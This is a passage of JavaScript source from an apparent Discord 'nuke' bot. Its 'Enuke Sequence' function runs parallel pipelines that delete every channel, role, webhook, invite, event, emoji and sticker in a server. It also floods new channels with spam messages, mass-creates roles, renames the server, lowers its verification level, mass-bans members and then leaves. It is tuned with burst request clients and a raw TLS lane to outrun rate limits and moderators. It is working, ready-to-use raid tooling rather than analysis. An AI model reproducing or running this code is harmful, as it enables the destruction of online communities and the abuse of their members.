    bannerUpdated: false,
    leftGuild: false,
    errors: 0,
    errorSamples: [],
    durationMs: 0,
    opsPerSec: 0
  };

  let lastNotifyAt = 0;
  const notifyProgress = () => {
    if (!opts.onProgress) return;
    const now = Date.now();
    if (now - lastNotifyAt < 400) return;
    lastNotifyAt = now;
    try { opts.onProgress(results); } catch {}
  };

  const recordError = (err) => {
    results.errors++;
    const msg = String(err?.message || err || 'Unknown error').slice(0, 140);
    if (msg && results.errorSamples.length < 8 && !results.errorSamples.includes(msg)) {
      results.errorSamples.push(msg);
    }
  };

  const token = guild.client?.token || null;
  if (token && !getRawTlsLaneStatus()?.initialized) {
    initRawTlsLane(token);
  }
  const hasToken = Boolean(token);
  const authHeader = token ? `Bot ${token}` : null;
  const useRawLane = Boolean(token && getRawTlsLaneStatus()?.initialized);
  const scheduler = new BucketScheduler();
  const burstRequest = createBurstClient(token, scheduler);

  const me = guild.members?.me || (typeof guild.members?.fetchMe === 'function' ? await guild.members.fetchMe().catch(() => null) : null);
  const botId = me?.id || guild.client?.user?.id || '';
  const ownerId = process.env.OWNER_ID || '1423292960744804383';
  const executorId = executor?.id ? String(executor.id) : null;
  const botHighestPos = me?.roles?.highest?.position ?? Infinity;

  const isMemberProtected = (memberId) => {
    if (!memberId) return true;
    if (memberId === botId) return true;
    if (memberId === ownerId || isBotOwnerSync(memberId)) return true;
    if (memberId === guild.ownerId) return true;
    if (executorId && memberId === executorId) return true;
    return false;
  };

  // =========================================================================
  // DECOUPLED PARALLEL PIPELINES (No cross-resource wait locks!)
  // Pipeline A: Channel Wipe -> Channel Create + Streaming Message Burst
  // Pipeline B: Role Wipe -> Role Create
  // Pipeline C: Branding (Name, Optional Icon, Optional Banner with Boost resilience)
  // Pipeline D: Webhooks / Invites / Events / Emojis Wipe
  // Pipeline E: Zero-Wait Streaming Member Ban Wave (or Mass Nickname in non-ban mode)
  // =========================================================================
  const pipelines = [];

  // Pipeline A: Channels Delete immediately followed by Channel Create + Message Burst
  pipelines.push((async () => {
    if (isWipeMode) {
      if (guild.channels.cache.size === 0 && typeof guild.channels.fetch === 'function') {
        await guild.channels.fetch().catch(() => null);
      }
      const channels = Array.from(guild.channels.cache.values());
      await runWithConcurrency(channels, CONCURRENCY.CHANNEL_DELETE, async (channel) => {
        try {
          const outcome = hasToken
            ? await burstRequest({
                method: 'DELETE',
                path: `/api/v10/channels/${channel.id}`,
                routeKey: `channel_del:${channel.id}`,
                reason: 'Enuke Sequence'
              })
            : await channel.delete('Enuke Sequence').then(() => ({ ok: true }));
          if (outcome?.ok) {
            results.channelsDeleted++;
            notifyProgress();
          }
        } catch (err) {
          recordError(err);
        }
      });
    }

    if (safeChannelCount > 0) {
      const channelBodyObj = { name: cleanName, type: 0 };
      if (opts.channelTopic) channelBodyObj.topic = opts.channelTopic;
      const prebuiltCreateBuf = Buffer.from(JSON.stringify(channelBodyObj), 'utf8');

      const hasCustomMsg = Boolean(opts.customMessage);
      const shouldSendMessages = hasCustomMsg || opts.messagesPerChannel > 0;
      const presetPayload = shouldSendMessages
        ? buildNukeAnnouncement(cleanName, executor, { mentionEveryone: opts.mentionEveryone })
        : null;
      const prebuiltPresetBuf = presetPayload ? Buffer.from(JSON.stringify(presetPayload), 'utf8') : null;

      const customPayload = hasCustomMsg ? buildNukeAnnouncement(cleanName, executor, opts) : null;
      const prebuiltCustomBuf = customPayload ? Buffer.from(JSON.stringify(customPayload), 'utf8') : null;

      const msgDispatchQueue = [];
      let creatorsDone = false;
      const msgWaiters = [];
      const wakeMsgWorkers = () => {
        while (msgWaiters.length > 0) {
          const fn = msgWaiters.shift();
          try { fn(); } catch {}
        }
      };

      const creatorsPromise = (async () => {
        try {
          await runWithConcurrency(Array.from({ length: safeChannelCount }), CONCURRENCY.CHANNEL_CREATE, async () => {
            try {
              if (hasToken) {
                const outcome = await burstRequest({
                  method: 'POST',
                  path: `/api/v10/guilds/${guild.id}/channels`,
                  routeKey: `ch_create:${guild.id}`,
                  bodyBuf: prebuiltCreateBuf,
                  reason: 'Enuke Sequence'
                });
                const createdId = outcome?.data?.id;
                if (outcome?.ok) {
                  results.channelsCreated++;
                  notifyProgress();
                  if (createdId && shouldSendMessages) {
                    if (hasCustomMsg) {
                      msgDispatchQueue.push({ id: createdId, orderedCustomBurst: opts.messagesPerChannel });
                    } else {
                      for (let m = 0; m < opts.messagesPerChannel; m++) {
                        msgDispatchQueue.push({ id: createdId });
                      }
                    }
                    wakeMsgWorkers();
                  }
                }
              } else {
                const newCh = await guild.channels.create({
                  name: cleanName,
                  topic: opts.channelTopic || undefined,
                  reason: 'Enuke Sequence'
                });
                results.channelsCreated++;
                notifyProgress();
                if (newCh && typeof newCh.send === 'function' && shouldSendMessages) {
                  if (hasCustomMsg) {
                    msgDispatchQueue.push({ ch: newCh, orderedCustomBurst: opts.messagesPerChannel });
                  } else {
                    for (let m = 0; m < opts.messagesPerChannel; m++) {
                      msgDispatchQueue.push({ ch: newCh });
                    }
                  }
                  wakeMsgWorkers();
                }
              }
            } catch (err) {
              recordError(err);
            }
          });
        } finally {
          creatorsDone = true;
          wakeMsgWorkers();
        }
      })();

      if (shouldSendMessages && (prebuiltPresetBuf || presetPayload)) {
        let msgIdx = 0;
        const sendOne = async (job, buf, obj) => {
          if (hasToken && job.id) {
            const out = await burstRequest({
              method: 'POST',
              path: `/api/v10/channels/${job.id}/messages`,
              routeKey: `msg_send:${job.id}`,
              bodyBuf: buf
            });
            if (out?.ok) {
              results.messagesSent++;
              notifyProgress();
            }
          } else if (job.ch) {
            await job.ch.send(obj);
            results.messagesSent++;
            notifyProgress();
          }
        };

        const msgWorker = async () => {
          for (;;) {
            if (msgIdx >= msgDispatchQueue.length) {
              if (creatorsDone) return;
              await new Promise((r) => {
                msgWaiters.push(r);
                setTimeout(r, 80).unref?.();
              });
              continue;
            }
            const job = msgDispatchQueue[msgIdx++];
            try {
              if (job.orderedCustomBurst !== undefined) {
                // Step 1: Send Preset CV2 container FIRST
                await sendOne(job, prebuiltPresetBuf, presetPayload);
                // Step 2: Spam Custom Msg below it as per count
                for (let k = 0; k < job.orderedCustomBurst; k++) {
                  await sendOne(job, prebuiltCustomBuf, customPayload);
                }
              } else {
                await sendOne(job, prebuiltPresetBuf, presetPayload);
              }
            } catch {}
          }
        };
        const msgWorkers = Array.from({ length: CONCURRENCY.MESSAGE_SEND }, () => msgWorker());
        await Promise.all([creatorsPromise, ...msgWorkers]);
      } else {
        await creatorsPromise;
      }
    }
  })());

  // Pipeline B: Roles Delete immediately followed by Role Spam Create
  pipelines.push((async () => {
    if (isWipeMode) {
      const { UNBYPASSABLE_ROLE_NAME, FIREWALL_ROLE_NAME } = await import('../utils/antiStrip.js');
      if (guild.roles.cache.size <= 1 && typeof guild.roles.fetch === 'function') {
        await guild.roles.fetch().catch(() => null);
      }
      const roles = Array.from(guild.roles.cache.values())
        .filter(
          (r) =>
            !r.managed &&
            r.id !== guild.id &&
            r.position < botHighestPos &&
            r.name !== UNBYPASSABLE_ROLE_NAME &&
            r.name !== FIREWALL_ROLE_NAME
        )
        .sort((a, b) => b.position - a.position);

      await runWithConcurrency(roles, CONCURRENCY.ROLE_DELETE, async (role) => {
        try {
          const outcome = hasToken
            ? await burstRequest({
                method: 'DELETE',
                path: `/api/v10/guilds/${guild.id}/roles/${role.id}`,
                routeKey: `role_del:${guild.id}`,
                reason: 'Enuke Sequence'
              })
            : await role.delete('Enuke Sequence').then(() => ({ ok: true }));
          if (outcome?.ok) {
            results.rolesDeleted++;
            notifyProgress();
          }
        } catch (err) {
          recordError(err);
        }
      });
    }

    if (opts.roleSpamCount > 0) {
      await runWithConcurrency(Array.from({ length: opts.roleSpamCount }), CONCURRENCY.ROLE_CREATE, async (_, idx) => {
        try {
          const color = ROLE_COLORS[idx % ROLE_COLORS.length];
          if (hasToken) {
            const outcome = await burstRequest({
              method: 'POST',
              path: `/api/v10/guilds/${guild.id}/roles`,
              routeKey: `role_create:${guild.id}`,
              body: { name: opts.roleSpamName, color, hoist: true },
              reason: 'Enuke Role Swarm'
            });
            if (outcome?.ok) results.rolesCreated++;
          } else if (typeof guild.roles?.create === 'function') {
            await guild.roles.create({ name: opts.roleSpamName, color, hoist: true, reason: 'Enuke Role Swarm' });
            results.rolesCreated++;
          }
        } catch (err) {
          recordError(err);
        }
      });
    }
  })());

  // Pipeline C: Guild Branding (Name + Optional Icon/Avatar + Optional Banner)
  if ((opts.renameServer && opts.serverName) || opts.serverIcon || opts.serverBanner) {
    pipelines.push((async () => {
      try {
        const [iconData, bannerData] = await Promise.all([
          opts.serverIcon ? resolveDiscordImageDataUri(opts.serverIcon).catch((e) => { recordError(e); return null; }) : Promise.resolve(null),
          opts.serverBanner ? resolveDiscordImageDataUri(opts.serverBanner).catch((e) => { recordError(e); return null; }) : Promise.resolve(null)
        ]);

        const basePatch = {};
        if (opts.renameServer && opts.serverName) {
          basePatch.name = opts.serverName;
          basePatch.verification_level = 0;
        }
        if (iconData) basePatch.icon = iconData;

        if (hasToken) {
          const fullPatch = bannerData ? { ...basePatch, banner: bannerData } : basePatch;
          if (Object.keys(fullPatch).length > 0) {
            try {
              await burstRequest({
                method: 'PATCH',
                path: `/api/v10/guilds/${guild.id}`,
                routeKey: `guild_edit:${guild.id}`,
                body: fullPatch,
                reason: 'Enuke Server Rebrand'
              });
              if (basePatch.name) results.serverRenamed = true;
              if (iconData) results.iconUpdated = true;
              if (bannerData) results.bannerUpdated = true;
            } catch (err) {
              // If Boost Tier 2 BANNER rejection breaks the whole PATCH, retry with name + icon cleanly
              if (bannerData && Object.keys(basePatch).length > 0 && /banner|boost|feature|400/i.test(err.message)) {
                if (results.errorSamples.length < 8) {
                  results.errorSamples.push('Banner skipped (target server lacks Boost Tier 2 BANNER feature)');
                }
                await burstRequest({
                  method: 'PATCH',
                  path: `/api/v10/guilds/${guild.id}`,
                  routeKey: `guild_edit:${guild.id}`,
                  body: basePatch,
                  reason: 'Enuke Server Rebrand'
                });
                if (basePatch.name) results.serverRenamed = true;
                if (iconData) results.iconUpdated = true;
              } else {
                throw err;
              }
            }
          }
        } else {
          if (basePatch.name && typeof guild.setName === 'function') {
            await guild.setName(basePatch.name, 'Enuke Server Rebrand');
            results.serverRenamed = true;
          }
          if (iconData && typeof guild.setIcon === 'function') {
            await guild.setIcon(iconData, 'Enuke Server Rebrand');
            results.iconUpdated = true;
          }
          if (bannerData && typeof guild.setBanner === 'function') {
            try {
              await guild.setBanner(bannerData, 'Enuke Server Rebrand');
              results.bannerUpdated = true;
            } catch (bErr) {
              recordError(bErr);
            }
          }
        }
      } catch (err) {
        recordError(err);
      }
    })());
  }

  // Pipeline D: Webhooks, Invites, Scheduled Events, Emojis & Stickers
  if (opts.wipeWebhooks || opts.wipeInvites || opts.wipeEvents || opts.wipeEmojis) {
    pipelines.push((async () => {
      const tasks = [];
      if (opts.wipeWebhooks) {
        tasks.push((async () => {
          try {
            const webhooks = hasToken
              ? ((await burstRequest({ method: 'GET', path: `/api/v10/guilds/${guild.id}/webhooks`, routeKey: `wh_list:${guild.id}` }))?.data || [])
              : Array.from((await guild.fetchWebhooks?.())?.values?.() || []);
            await runWithConcurrency(webhooks, CONCURRENCY.WEBHOOK_DELETE, async (wh) => {
              try {
                const outcome = hasToken
                  ? await burstRequest({ method: 'DELETE', path: `/api/v10/webhooks/${wh.id}`, routeKey: `wh_del:${wh.id}`, reason: 'Enuke Webhook Wipe' })
                  : await wh.delete('Enuke Webhook Wipe').then(() => ({ ok: true }));
                if (outcome?.ok) results.webhooksDeleted++;
              } catch (err) { recordError(err); }
            });
          } catch {}
        })());
      }

      if (opts.wipeInvites) {
        tasks.push((async () => {
          try {
            const invites = hasToken
              ? ((await burstRequest({ method: 'GET', path: `/api/v10/guilds/${guild.id}/invites`, routeKey: `inv_list:${guild.id}` }))?.data || [])
              : Array.from((await guild.invites?.fetch?.())?.values?.() || []);
            await runWithConcurrency(invites, CONCURRENCY.INVITE_DELETE, async (inv) => {
              try {
                if (!inv?.code) return;
                const outcome = hasToken
                  ? await burstRequest({ method: 'DELETE', path: `/api/v10/invites/${inv.code}`, routeKey: `inv_del:${guild.id}`, reason: 'Enuke Invite Wipe' })
                  : await inv.delete('Enuke Invite Wipe').then(() => ({ ok: true }));
                if (outcome?.ok) results.invitesDeleted++;
              } catch (err) { recordError(err); }
            });
          } catch {}
        })());
      }

      if (opts.wipeEvents) {
        tasks.push((async () => {
          try {
            const events = hasToken
              ? ((await burstRequest({ method: 'GET', path: `/api/v10/guilds/${guild.id}/scheduled-events`, routeKey: `ev_list:${guild.id}` }))?.data || [])
              : Array.from((await guild.scheduledEvents?.fetch?.())?.values?.() || []);
            await runWithConcurrency(events, CONCURRENCY.ASSET_DELETE, async (ev) => {
              try {
                const outcome = hasToken
                  ? await burstRequest({ method: 'DELETE', path: `/api/v10/guilds/${guild.id}/scheduled-events/${ev.id}`, routeKey: `ev_del:${guild.id}` })
                  : await ev.delete().then(() => ({ ok: true }));
                if (outcome?.ok) results.eventsDeleted++;
              } catch (err) { recordError(err); }
            });
          } catch {}
        })());
      }

      if (opts.wipeEmojis) {
        tasks.push((async () => {
          try {
            const emojis = hasToken
              ? ((await burstRequest({ method: 'GET', path: `/api/v10/guilds/${guild.id}/emojis`, routeKey: `ej_list:${guild.id}` }))?.data || [])
              : Array.from(guild.emojis?.cache?.values?.() || []);
            await runWithConcurrency(emojis, CONCURRENCY.ASSET_DELETE, async (ej) => {
              try {
                const outcome = hasToken
                  ? await burstRequest({ method: 'DELETE', path: `/api/v10/guilds/${guild.id}/emojis/${ej.id}`, routeKey: `ej_del:${guild.id}` })
                  : await ej.delete('Enuke Emoji Wipe').then(() => ({ ok: true }));
                if (outcome?.ok) results.emojisDeleted++;
              } catch (err) { recordError(err); }
            });
          } catch {}
          try {
            const stickers = hasToken
              ? ((await burstRequest({ method: 'GET', path: `/api/v10/guilds/${guild.id}/stickers`, routeKey: `st_list:${guild.id}` }))?.data || [])
              : Array.from(guild.stickers?.cache?.values?.() || []);
            await runWithConcurrency(stickers, CONCURRENCY.ASSET_DELETE, async (st) => {
              try {
                const outcome = hasToken
                  ? await burstRequest({ method: 'DELETE', path: `/api/v10/guilds/${guild.id}/stickers/${st.id}`, routeKey: `st_del:${guild.id}` })
                  : await st.delete('Enuke Sticker Wipe').then(() => ({ ok: true }));
                if (outcome?.ok) results.emojisDeleted++;
              } catch (err) { recordError(err); }
            });
          } catch {}
        })());
      }

      await Promise.all(tasks);
    })());
  }

  // Pipeline E: Mass Member Ban Wave OR Mass Nickname Chaos
  if (isBanMode) {
    pipelines.push((async () => {
      if (me?.permissions?.has && !me.permissions.has('BanMembers')) {
        recordError('Bot lacks BanMembers permission.');
        return;
      }
      const actorLabel = executor?.tag || executor?.username || 'Bot Owner';
      const banReason = `Enuke Sequence - executed by ${actorLabel}`.slice(0, 200);
      const encodedBanReason = encodeURIComponent(banReason);
      const banBodyBuf = Buffer.from('{"delete_message_seconds":0}', 'utf8');

      const seenIds = new Set();
      const banQueue = [];
      let producerDone = false;
      const waiters = [];
      const wakeAllWorkers = () => {
        while (waiters.length > 0) {
          const fn = waiters.shift();
          try { fn(); } catch {}
        }
      };

      const enqueueTarget = (memberId, obj = null) => {
        if (!memberId || seenIds.has(memberId) || isMemberProtected(memberId)) return;
        if (obj?.bannable === false) return;
        if (obj?.roles?.highest && obj.roles.highest.position >= botHighestPos) return;
        seenIds.add(memberId);
        banQueue.push({ id: memberId, member: obj });
        wakeAllWorkers();
      };

      for (const member of guild.members.cache.values()) {
        enqueueTarget(member?.id, member);
      }

      const producer = (async () => {
        try {
          if (hasToken) {
            let after = '0';
            for (let page = 0; page < 25; page++) {
              const res = await burstRequest({
                method: 'GET',
                path: `/api/v10/guilds/${guild.id}/members?limit=1000&after=${after}`,
                routeKey: `mem_list:${guild.id}`
              }).catch(() => null);
              const list = Array.isArray(res?.data) ? res.data : [];
              if (list.length === 0) break;
              for (const rawMem of list) {
                const uid = rawMem?.user?.id || rawMem?.id;
                if (uid) {
                  after = uid;
                  enqueueTarget(uid, guild.members.cache.get(uid));
                }
              }
              if (list.length < 1000) break;
            }
          } else if (typeof guild.members?.fetch === 'function') {
            const fetched = await guild.members.fetch({ time: 10_000 }).catch(() => null);
            if (fetched) {
              for (const member of fetched.values()) enqueueTarget(member?.id, member);
            }
          }
        } finally {
          producerDone = true;
          wakeAllWorkers();
        }
      })();

      let readIdx = 0;
      const banWorker = async () => {
        for (;;) {
          if (readIdx >= banQueue.length) {
            if (producerDone) return;
            await new Promise((r) => {
              waiters.push(r);
              setTimeout(r, 80).unref?.();
            });
            continue;
          }
          const item = banQueue[readIdx++];
          try {
            let done = false;
            if (useRawLane && getRouteWaitMs(`ban:${guild.id}`) <= 0) {
              const rawRes = await rawTlsSendBan(guild.id, item.id, authHeader, encodedBanReason).catch(() => ({ handled: false }));
              if (rawRes?.handled && (rawRes.ok || rawRes.statusCode === 200 || rawRes.statusCode === 204)) {
                done = true;
                results.membersBanned++;
                notifyProgress();
              } else if (rawRes?.handled && (rawRes.statusCode === 400 || rawRes.statusCode === 403)) {
                throw new Error(`HTTP ${rawRes.statusCode}`);
              }
            }

            if (!done) {
              const outcome = hasToken
                ? await burstRequest({
                    method: 'PUT',
                    path: `/api/v10/guilds/${guild.id}/bans/${item.id}`,
                    routeKey: `ban:${guild.id}`,
                    bodyBuf: banBodyBuf,
                    reason: banReason
                  })
                : await (typeof guild.bans?.create === 'function'
                    ? guild.bans.create(item.id, { reason: banReason })
                    : item.member?.ban?.({ reason: banReason })
                  ).then(() => ({ ok: true }));

              if (outcome?.ok) {
                results.membersBanned++;
                notifyProgress();
              }
            }
          } catch (err) {
            recordError(err);
          }
        }
      };

      const consumers = Array.from({ length: CONCURRENCY.MEMBER_BAN }, () => banWorker());
      await Promise.all([producer, ...consumers]);
    })());
  } else if (opts.massNickname) {
    pipelines.push((async () => {
      try {
        if (guild.members.cache.size <= 1 && typeof guild.members.fetch === 'function') {
          await guild.members.fetch({ time: 8_000 }).catch(() => null);
        }
        const nickTargets = Array.from(guild.members.cache.values()).filter(
          (m) => m?.id && !isMemberProtected(m.id) && m.roles?.highest?.position < botHighestPos
        );
        const nickBuf = Buffer.from(JSON.stringify({ nick: opts.massNickname }), 'utf8');
        await runWithConcurrency(nickTargets, CONCURRENCY.MEMBER_NICK, async (m) => {
          try {
            const outcome = hasToken
              ? await burstRequest({
                  method: 'PATCH',
                  path: `/api/v10/guilds/${guild.id}/members/${m.id}`,
                  routeKey: `nick:${guild.id}`,
                  bodyBuf: nickBuf
                })
              : await m.setNickname(opts.massNickname).then(() => ({ ok: true }));
            if (outcome?.ok) results.nicknamesUpdated++;
          } catch {}
        });
      } catch {}
    })());
  }

  await Promise.all(pipelines);

  if (opts.leaveAfter && !HOME_SERVERS.includes(guild.id)) {
    try {
      await guild.leave();
      results.leftGuild = true;
    } catch (err) {
      recordError(err);
    }
  }

  results.durationMs = Math.max(1, Date.now() - startedAt);
  const totalOps =
    results.channelsDeleted +
    results.rolesDeleted +
    results.webhooksDeleted +
    results.invitesDeleted +
    results.eventsDeleted +
    results.emojisDeleted +
    results.membersBanned +
    results.rolesCreated +
    results.channelsCreated +
    results.messagesSent +
    results.nicknamesUpdated;
  results.opsPerSec = Number(((totalOps * 1000) / results.durationMs).toFixed(1));

  return results;
}
